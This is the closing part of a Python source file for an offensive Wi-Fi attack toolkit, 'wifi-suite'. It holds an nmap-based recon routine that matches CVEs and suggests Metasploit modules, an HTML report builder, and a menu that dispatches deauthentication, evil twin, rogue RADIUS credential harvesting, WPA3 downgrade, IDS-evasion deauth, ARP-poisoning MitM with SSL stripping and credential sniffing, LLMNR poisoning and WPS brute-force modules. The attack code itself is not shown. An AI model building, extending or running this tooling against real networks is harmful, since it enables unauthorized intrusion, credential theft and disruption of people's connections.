  .summary {{ background: #1a1a1a; border: 1px solid #333; padding: 15px; border-radius: 4px; margin: 10px 0; }}
  .host {{ background: #111; border: 1px solid #444; padding: 15px; margin: 20px 0; border-radius: 4px; }}
  .finding {{ border-left: 4px solid; padding: 10px; margin: 8px 0; background: #0a0a0a; }}
  .CRITICAL {{ border-color: #ff0000; }} .HIGH {{ border-color: #ff6600; }}
  .MEDIUM   {{ border-color: #ffaa00; }} .LOW  {{ border-color: #00cc44; }}
  .badge {{ display: inline-block; padding: 2px 8px; border-radius: 3px; font-weight: bold; font-size: 11px; }}
  .badge.CRITICAL {{ background: #ff0000; color: #fff; }}
  .badge.HIGH     {{ background: #ff6600; color: #fff; }}
  .badge.MEDIUM   {{ background: #ffaa00; color: #000; }}
  .badge.LOW      {{ background: #00cc44; color: #000; }}
  table {{ border-collapse: collapse; width: 100%; }}
  th {{ background: #222; color: #00ccff; text-align: left; padding: 6px 10px; }}
  td {{ border-bottom: 1px solid #222; padding: 5px 10px; }}
  .cve {{ color: #ff8800; font-weight: bold; }}
  .ref {{ color: #4af; text-decoration: none; }}
  .ref:hover {{ text-decoration: underline; }}
  .msf {{ color: #0f0; font-family: monospace; background: #0a1a0a; padding: 2px 6px; }}
  code {{ background: #1a1a1a; padding: 2px 6px; border-radius: 2px; }}
</style>
</head>
<body>
<h1>&#x1F4E1; AUTO RECON REPORT</h1>
<div class="summary">
  <b>Generated:</b> {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}<br>
  <b>Hosts scanned:</b> {total_hosts}<br>
  <b>Total findings:</b> {total_findings}<br>
  <b>Critical:</b> <span class="badge CRITICAL">{critical_count}</span>&nbsp;
  <b>High:</b> <span class="badge HIGH">{high_count}</span>
</div>
"""

    for host_ip, data in scan_results.items():
        services = data.get("services", {})
        findings = data.get("findings", [])
        os_info  = data.get("os", [])

        os_str = os_info[0]["name"] if os_info else "Unknown"
        port_count = sum(1 for k in services if not k.startswith("__"))

        html += f"""
<div class="host">
<h2>&#x1F5A5; {_html.escape(host_ip)}</h2>
<p><b>OS:</b> {_html.escape(os_str)} &nbsp; <b>Open ports:</b> {port_count} &nbsp; <b>Findings:</b> {len(findings)}</p>

<h3>Open Services</h3>
<table>
<tr><th>Port</th><th>Service</th><th>Product</th><th>Version</th><th>Extra</th></tr>
"""
        for port_key, svc in sorted(services.items()):
            if port_key.startswith("__"):
                continue
            html += (f"<tr>"
                     f"<td><code>{_html.escape(port_key)}</code></td>"
                     f"<td>{_html.escape(svc.get('service',''))}</td>"
                     f"<td>{_html.escape(svc.get('product',''))}</td>"
                     f"<td>{_html.escape(svc.get('version',''))}</td>"
                     f"<td>{_html.escape(svc.get('extrainfo','')[:60])}</td>"
                     f"</tr>\n")

        html += "</table>\n<h3>Vulnerability Findings</h3>\n"

        if not findings:
            html += "<p style='color:#888'>No matching CVEs found for detected service versions.</p>\n"
        else:
            for f in findings:
                sev   = _severity(f["cvss"])
                refs  = f.get("refs", {})
                msf   = f.get("msf_module") or ""
                edb   = refs.get("exploitdb") or ""
                nvd   = refs.get("nvd", "")
                html += f"""
<div class="finding {sev}">
  <span class="badge {sev}">{sev}</span>
  <span class="cve">{_html.escape(f['cve'])}</span>
  — CVSS <b>{f['cvss']}</b>
  — Port <code>{_html.escape(f['port'])}</code>
  — {_html.escape(f['product'])} {_html.escape(f['version'])}<br>
  <b>Description:</b> {_html.escape(f['description'])}<br>
  <b>References:</b>
  <a class="ref" href="{_html.escape(nvd)}" target="_blank">NVD</a>
  {"&nbsp;<a class='ref' href='" + _html.escape(edb) + "' target='_blank'>ExploitDB #" + str(f.get('edb_id','')) + "</a>" if edb else ""}
  {"<br><b>Metasploit:</b> <span class='msf'>" + _html.escape(msf) + "</span>" if msf else ""}
</div>
"""

        html += "</div>\n"

    html += f"""
<hr style="border-color:#333">
<p style="color:#555; font-size:11px">
  Generated by wifi-suite AutoRecon | {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}<br>
  JSON data: {_html.escape(json_path)}
</p>
</body></html>"""

    with open(html_path, "w") as f:
        f.write(html)

    return html_path


# ── Terminal display for scan results ─────────────────────────────────────────

def _print_host_result(host_ip: str, services: dict, findings: list):
    os_info = services.get("__os__", [])
    os_str  = os_info[0]["name"] if os_info else "Unknown OS"
    port_count = sum(1 for k in services if not k.startswith("__"))

    print(f"\n  {'═'*74}")
    print(f"  HOST: {host_ip}   OS: {os_str}   Open ports: {port_count}")
    print(f"  {'─'*74}")
    print(f"  {'PORT':<14} {'SERVICE':<14} {'PRODUCT':<22} {'VERSION':<18}")
    print(f"  {'─'*74}")
    for port_key, svc in sorted(services.items()):
        if port_key.startswith("__"):
            continue
        print(f"  {port_key:<14} {svc.get('service',''):<14} "
              f"{svc.get('product','')[:21]:<22} {svc.get('version','')[:17]:<18}")

    if findings:
        print(f"\n  VULNERABILITY FINDINGS ({len(findings)}):")
        print(f"  {'─'*74}")
        for f in findings:
            sev    = _severity(f["cvss"])
            col    = _severity_color(f["cvss"])
            msf    = f"  → msf: {f['msf_module']}" if f.get("msf_module") else ""
            edb    = f"  EDB#{f['edb_id']}" if f.get("edb_id") else ""
            print(f"  {col}[{sev:<8}]{RESET} CVSS:{f['cvss']:<4} {f['cve']:<18} "
                  f"port:{f['port']}")
            print(f"           {f['description']}")
            print(f"           {f['refs']['nvd']}{edb}")
            if f.get("msf_module"):
                print(f"           \033[0;32mMetasploit:\033[0m {f['msf_module']}")
            print()
    else:
        print(f"\n  No CVE matches found for detected service versions.")


# ── Main AutoRecon function ───────────────────────────────────────────────────

def auto_recon(iface=None):
    clear()
    print(f"\n  ╔══════════════════════════════════════════════════════════════╗")
    print(f"  ║   AUTO RECON + EXPLOIT SUGGESTER                             ║")
    print(f"  ║   Phase 1: Discovery  →  Phase 2: Nmap  →  Phase 3: CVE     ║")
    print(f"  ║   Phase 4: Exploits   →  Phase 5: HTML/JSON Report           ║")
    print(f"  ╚══════════════════════════════════════════════════════════════╝\n")

    if not _check_tool("nmap"):
        print("  [!] nmap not installed.")
        print("      sudo pacman -S nmap")
        press_enter(); return

    ensure_dir(RECON_DIR)

    # ── Target selection ──────────────────────────────────────────────────────
    print(f"  Target selection:")
    print(f"  [1] Subnet from detected WiFi networks")
    print(f"  [2] Specific IP or CIDR")
    print(f"  [3] All gateway IPs from detected networks")
    mode = safe_input("  Mode [1-3, default=1]: ").strip() or "1"

    targets = []

    if mode == "1":
        # Pull subnets from detected networks — use gateway MACs we know about
        gateways = set()
        with lock:
            for bssid, net in networks.items():
                # Try ARP table for known BSSIDs
                r = run(f"arp -n 2>/dev/null | grep '{bssid}' | awk '{{print $1}}'")
                for line in r.stdout.splitlines():
                    ip = line.strip()
                    if ip:
                        gateways.add(ip)

        # Fallback: use default route subnet
        def_iface, def_ip, def_gw = _get_default_iface_and_ip()
        if not gateways:
            gateways.add(def_gw)

        # Build /24 subnets from gateway IPs
        subnets = set()
        for gw in gateways:
            try:
                parts = gw.split(".")
                if len(parts) == 4:
                    subnets.add(".".join(parts[:3]) + ".0/24")
            except Exception:
                pass

        if not subnets:
            subnets = {".".join(def_ip.split(".")[:3]) + ".0/24"}

        print(f"\n  Detected subnets: {', '.join(subnets)}")
        for subnet in subnets:
            targets.append(subnet)

    elif mode == "2":
        raw = safe_input("  IP or CIDR (e.g. 192.168.1.0/24 or 192.168.1.1): ").strip()
        if raw:
            targets.append(raw)
        else:
            print("  [!] No target entered."); press_enter(); return

    elif mode == "3":
        r = run("ip route | awk '/default/{print $3}'")
        gws = [l.strip() for l in r.stdout.splitlines() if l.strip()]
        if not gws:
            print("  [!] No default gateways detected."); press_enter(); return
        targets = gws
        print(f"  Gateway IPs: {', '.join(gws)}")

    if not targets:
        print("  [!] No targets to scan."); press_enter(); return

    # ── Scan profile ──────────────────────────────────────────────────────────
    print(f"\n  Scan profile:")
    print(f"  [1] Quick   — top 100 ports, fast (-T4 -F)")
    print(f"  [2] Standard — all ports, version detection, default scripts  [recommended]")
    print(f"  [3] Deep    — all ports, OS detect, aggressive (-A)")
    print(f"  [4] Stealth — selected common ports, slow (-T2 -sS)")
    print(f"  [5] UDP     — top 100 UDP ports")
    profile_map = {"1":"quick","2":"standard","3":"deep","4":"stealth","5":"udp"}
    prof_ch = safe_input("  Profile [1-5, default=2]: ").strip() or "2"
    scan_profile = profile_map.get(prof_ch, "standard")

    # ── Live NVD lookup ───────────────────────────────────────────────────────
    do_nvd = safe_input("\n  Query NVD API for additional CVEs? (requires internet) [y/N]: ").strip().lower() == "y"

    if safe_input(f"\n  Scan {len(targets)} target(s) with '{scan_profile}' profile? [y/N]: ").strip().lower() != "y":
        return

    # ── Execute ───────────────────────────────────────────────────────────────
    all_results = {}

    for target in targets:
        # Host discovery first (unless single IP)
        if "/" in target:
            print(f"\n  [*] Host discovery on {target}...")
            hosts = _discover_hosts(target)
            if not hosts:
                print(f"  [!] No live hosts found in {target}")
                continue
            print(f"  [+] {len(hosts)} live hosts: {', '.join(hosts[:10])}"
                  + ("..." if len(hosts) > 10 else ""))
        else:
            hosts = [target]

        for host_ip in hosts:
            print(f"\n  [*] Scanning {host_ip} ({scan_profile})...")
            services = _nmap_scan(host_ip, scan_profile)

            if "__error__" in services:
                print(f"  [!] Nmap parse error: {services['__error__']}")

            # CVE matching
            findings = _match_cves(services)

            # Optional live NVD lookup for CPEs
            if do_nvd:
                for port_key, svc in services.items():
                    if port_key.startswith("__"):
                        continue
                    for cpe in svc.get("cpe", [])[:2]:
                        nvd_hits = _nvd_lookup(cpe, max_results=3)
                        for hit in nvd_hits:
                            # Only add if not already in findings
                            if not any(f["cve"] == hit["cve"] for f in findings):
                                findings.append({
                                    "port":        port_key,
                                    "product":     svc.get("product", ""),
                                    "version":     svc.get("version", ""),
                                    "cve":         hit["cve"],
                                    "cvss":        hit["cvss"],
                                    "description": hit["desc"][:120],
                                    "edb_id":      None,
                                    "msf_module":  None,
                                    "refs": {
                                        "nvd": f"https://nvd.nist.gov/vuln/detail/{hit['cve']}",
                                        "exploitdb": None,
                                        "msf": None,
                                    }
                                })

            findings.sort(key=lambda x: x["cvss"], reverse=True)

            os_info = services.get("__os__", [])
            all_results[host_ip] = {
                "services": services,
                "findings": findings,
                "os":       os_info,
            }

            _print_host_result(host_ip, services, findings)

    if not all_results:
        print("\n  [!] No results collected.")
        press_enter(); return

    # ── Summary ───────────────────────────────────────────────────────────────
    total_f    = sum(len(v["findings"]) for v in all_results.values())
    critical_f = sum(1 for v in all_results.values() for f in v["findings"] if f["cvss"] >= 9.0)
    high_f     = sum(1 for v in all_results.values() for f in v["findings"] if 7.0 <= f["cvss"] < 9.0)

    print(f"\n  {'═'*74}")
    print(f"  SCAN COMPLETE")
    print(f"  Hosts: {len(all_results)}   Findings: {total_f}   "
          f"\033[1;31mCritical: {critical_f}\033[0m   \033[0;31mHigh: {high_f}\033[0m")
    print(f"  {'═'*74}\n")

    # ── Report ────────────────────────────────────────────────────────────────
    print(f"  [*] Generating HTML + JSON report...")
    html_path = _generate_report(all_results, RECON_DIR)
    print(f"  [✓] Report saved:")
    print(f"      HTML : {html_path}")
    print(f"      JSON : {html_path.replace('.html','.json')}")
    print(f"\n  Open in browser:")
    print(f"      firefox {html_path} &")

    press_enter()


# ══════════════════════════════════════════════════════════════════════════════
#  MAIN ACTION MENU
# ══════════════════════════════════════════════════════════════════════════════

def post_scan_menu(iface, target):
    while True:
        clear()
        bssid      = target["bssid"]
        hs_status  = "★ CAPTURED" if bssid in handshakes else "none"
        capfile    = cap_path(target["ssid"], bssid)
        cap_exists = os.path.exists(capfile)
        wep_tag    = "  ◄ WEP DETECTED" if "WEP" in target["enc"] else ""
        # Warn about Evil Twin single-adapter requirement upfront in the menu
        all_ifaces_now = [i.strip() for i in
                          run("iw dev | awk '/Interface/{print $2}'").stdout.splitlines()
                          if i.strip()]
        et_warn = "" if any("mon" not in i for i in all_ifaces_now) else "  ◄ NEEDS 2ND ADAPTER"

        print(f"\n  ┌────────────────────────────────────────────────────────────┐")
        print(f"  │  TARGET  : {target['ssid']:<48}│")
        print(f"  │  BSSID   : {bssid:<48}│")
        print(f"  │  CH/ENC  : {target['channel']:<4}  {target['enc']:<43}│")
        print(f"  │  STATUS  : {hs_status:<48}│")
        print(f"  └────────────────────────────────────────────────────────────┘\n")

        # GPS tag status
        gps_status = "✓ FIX" if gps_has_fix() else "· NO FIX"
        # WPA3 detection hint from enc field
        wpa3_tag = "  ◄ WPA3 DETECTED — DOWNGRADE READY" if "WPA3" in target["enc"] or "SAE" in target["enc"] else ""

        print(f"  ── RECONNAISSANCE ──────────────────────────────────────────────")
        print(f"  [1]   Live Client Scanner     active clients + signal")
        print(f"  [12]  Probe Request Sniffer   see what every device is looking for")
        print(f"  [13]  Hidden SSID Revealer    uncover hidden network names")
        print(f"  [14]  Signal Strength Tracker live dBm graph + sparkline")
        print(f"  [16]  Passive Fingerprinter   OS/device ID from IE fields — zero TX")
        print(f"  [20]  GPS + Vendor Dashboard  wardriving map, vendor ID, KML/Wigle export  GPS:{gps_status}")
        print(f"")
        print(f"  ── SETUP ───────────────────────────────────────────────────────")
        print(f"  [15]  MAC Spoofer             randomise or set interface MAC")
        print(f"")
        print(f"  ── ATTACK ──────────────────────────────────────────────────────")
        print(f"  [2]   PMKID Attack            no client needed, modern WPA2")
        print(f"  [3]   Deauth Attack           disconnect clients")
        print(f"  [17]  IDS-Evasion Deauth      randomised MAC/timing/reason — WIDS bypass")
        print(f"  [4]   Capture Handshake       auto deauth + EAPOL sniff")
        print(f"  [18]  EAPOL Replay Attack     force msg2 without deauth — bypasses 802.11w")
        print(f"  [5]   Full Auto Attack        channel lock → clients → deauth → capture → 6-stage crack")
        print(f"  [10]  WEP Crack{wep_tag}")
        print(f"  [11]  Evil Twin AP            clone + captive portal option{et_warn}")
        print(f"  [19]  Rogue RADIUS            WPA-Enterprise → MSCHAPv2 harvest{et_warn}")
        print(f"  [21]  Karma Attack            respond to probes → auto-associate victims")
        print(f"  [22]  WPA3 Downgrade          SAE jam → force WPA2 fallback + capture{wpa3_tag}")
        print(f"  [23]  Beacon Spammer          flood air with hundreds of fake APs")
        print(f"  [24]  Beacon Cloner           replicate target AP beacon byte-for-byte")
        print(f"  [25]  Beacon Jammer           suppress AP — make it vanish from scanners")
        print(f"  [26]  Beacon Fuzzer           malformed beacons — driver crash/vuln test")
        print(f"  [27]  Yersinia L2 Attacks     STP/DHCP/CDP/VLAN — wired LAN framework")
        print(f"  [28]  NetAttack IP/Net        IP Spoof/SYN Flood/ICMP Redirect/RIP/DNS/Frag")
        print(f"  [29]  Auto Recon + CVE        Nmap scan → service detect → CVE match → HTML report")
        print(f"")
        print(f"  ── ADVANCED MODULES ────────────────────────────────────────────")
        print(f"  [30]  MitM Engine             ARP poison + SSL strip + live credential sniffer")
        print(f"  [31]  LLMNR / NBT-NS Poison   Responder-style NTLMv2 hash capture")
        print(f"  [32]  Advanced Cracker         CPU+GPU pipeline: wordlist→rules→combinator→mask")
        print(f"  [33]  Traffic Analyzer         Passive session map + credential extraction")
        print(f"  [34]  WPS Attack               Pixie Dust + PIN brute + default PINs")
        print(f"")
        print(f"  ── ANALYSIS ────────────────────────────────────────────────────")
        print(f"  [6]   Validate Capture" + ("  ✓ cap exists" if cap_exists else ""))
        print(f"  [7]   Crack Handshake" + ("  ✓ ready" if cap_exists else ""))
        print(f"  [8]   Crack Existing File")
        print(f"")
        print(f"  ── NAVIGATION ──────────────────────────────────────────────────")
        print(f"  [9]   Re-scan")
        print(f"  [0]   Exit\n")

        choice = safe_input("  Choose: ").strip()

        if   choice == "1":   live_client_scanner(iface, target)
        elif choice == "12":  probe_sniffer(iface)
        elif choice == "13":  hidden_ssid_revealer(iface)
        elif choice == "14":  signal_tracker(iface, target)
        elif choice == "15":  mac_spoofer(iface)
        elif choice == "16":  passive_fingerprinter(iface)
        elif choice == "17":  ids_evasion_deauth(iface, target)
        elif choice == "18":  eapol_replay_attack(iface, target)
        elif choice == "19":  rogue_radius_attack(iface, target)
        elif choice == "20":  gps_vendor_dashboard(iface)
        elif choice == "21":  karma_attack(iface)
        elif choice == "22":  wpa3_downgrade_attack(iface, target)
        elif choice == "23":  beacon_spammer(iface)
        elif choice == "24":  beacon_cloner(iface, target)
        elif choice == "25":  beacon_jammer(iface, target)
        elif choice == "26":  beacon_fuzzer(iface, target)
        elif choice == "27":  yersinia_menu(iface)
        elif choice == "28":  netattack_menu(iface)
        elif choice == "29":  auto_recon(iface)
        elif choice == "30":
            if _modules and _modules.available("mitm"):
                _modules.get("mitm").run_mitm(iface, target)
            else:
                print("  [!] MitM module not loaded. Check modules/mitm.py"); press_enter()
        elif choice == "31":
            if _modules and _modules.available("llmnr"):
                _modules.get("llmnr").run_llmnr(iface, target)
            else:
                print("  [!] LLMNR module not loaded. Check modules/llmnr.py"); press_enter()
        elif choice == "32":
            if _modules and _modules.available("cracker"):
                _cf = cap_path(target["ssid"], target["bssid"])
                _modules.get("cracker").run_cracker(
                    iface=iface,
                    cap_file=_cf if os.path.exists(_cf) else None,
                    bssid=target.get("bssid",""),
                    ssid=target.get("ssid",""),
                    hash_type="wpa2cap" if (os.path.exists(_cf) and _cf.endswith(".cap")) else None,
                )
            else:
                print("  [!] Cracker module not loaded. Check modules/cracker.py"); press_enter()
        elif choice == "33":
            if _modules and _modules.available("traffic"):
                _modules.get("traffic").run_traffic(iface, target)
            else:
                print("  [!] Traffic module not loaded. Check modules/traffic.py"); press_enter()
        elif choice == "34":
            if _modules and _modules.available("wps"):
                _modules.get("wps").run_wps(iface, target)
            else:
                print("  [!] WPS module not loaded. Check modules/wps.py"); press_enter()
        elif choice == "2":   pmkid_attack(iface, target)
        elif choice == "3":   deauth_menu(iface, target)
        elif choice == "4":   capture_handshake(iface, target)
        elif choice == "5":   full_auto_attack(iface, target)
        elif choice == "6":   validate_menu(target)
        elif choice == "7":
            if cap_exists:
                crack_handshake(capfile, bssid, target["ssid"], wordlist=DEFAULT_WORDLIST, skip_prompt=True)
            else:
                print(f"\n  [!] No capture yet. Run [4] first to capture a handshake.")
                press_enter()
        elif choice == "8":   crack_existing_menu()
        elif choice == "10":  wep_attack(iface, target)
        elif choice == "11":  evil_twin_attack(iface, target)
        elif choice == "9":   return "rescan"
        elif choice == "0":   return "exit"

# ══════════════════════════════════════════════════════════════════════════════
#  MAIN
# ══════════════════════════════════════════════════════════════════════════════

def cleanup(mon_iface):
    stop_event.set()
    gps_stop()
    time.sleep(1)
    stop_monitor_mode(mon_iface)

def main():
    global IFACE_ORIGINAL, IFACE_MON

    check_root()
    check_dep("airmon-ng",   "sudo pacman -S aircrack-ng")
    check_dep("aircrack-ng", "sudo pacman -S aircrack-ng")

    IFACE_ORIGINAL = sys.argv[1] if len(sys.argv) > 1 else detect_wireless_iface()

    # ── Module startup report ──────────────────────────────────────────────────
    print(f"\n  ╔══════════════════════════════════════════════════════════════╗")
    print(f"  ║   WiFi Suite  v3.0  — Module System                         ║")
    print(f"  ╚══════════════════════════════════════════════════════════════╝")
    if _loaded:
        print(f"  \033[1;32m[✓]\033[0m Modules loaded : {', '.join(_loaded)}")
    if _failed:
        print(f"  \033[1;33m[!]\033[0m Modules failed : {', '.join(n for n,_ in _failed)}")
    if not _loaded and not _failed:
        print(f"  \033[1;33m[!]\033[0m No modules found. Place modules/ directory next to wifi_suite.py")
    print(f"  Interface: {IFACE_ORIGINAL}\n")

    IFACE_MON = start_monitor_mode(IFACE_ORIGINAL)

    # Auto-start GPS reader in background — enriches scan data silently
    print(f"[*] Starting GPS reader (background)...")
    gps_start()

    signal.signal(signal.SIGINT, lambda s, f: stop_event.set())

    try:
        while True:
            stop_event.clear()
            with lock:
                networks.clear()
                clients.clear()

            threading.Thread(target=channel_hop,  args=(IFACE_MON,), daemon=True).start()
            threading.Thread(target=display_loop, args=(IFACE_MON,), daemon=True).start()

            try:
                sniff(iface=IFACE_MON, prn=handle_pkt, store=False,
                      stop_filter=lambda _: stop_event.is_set())
            except Exception as e:
                print(f"[!] Sniff error: {e}")

            stop_event.set()
            time.sleep(0.5)

            target = select_target()
            if not target:
                break

            if post_scan_menu(IFACE_MON, target) != "rescan":
                break

    finally:
        cleanup(IFACE_MON)

if __name__ == "__main__":
    main()
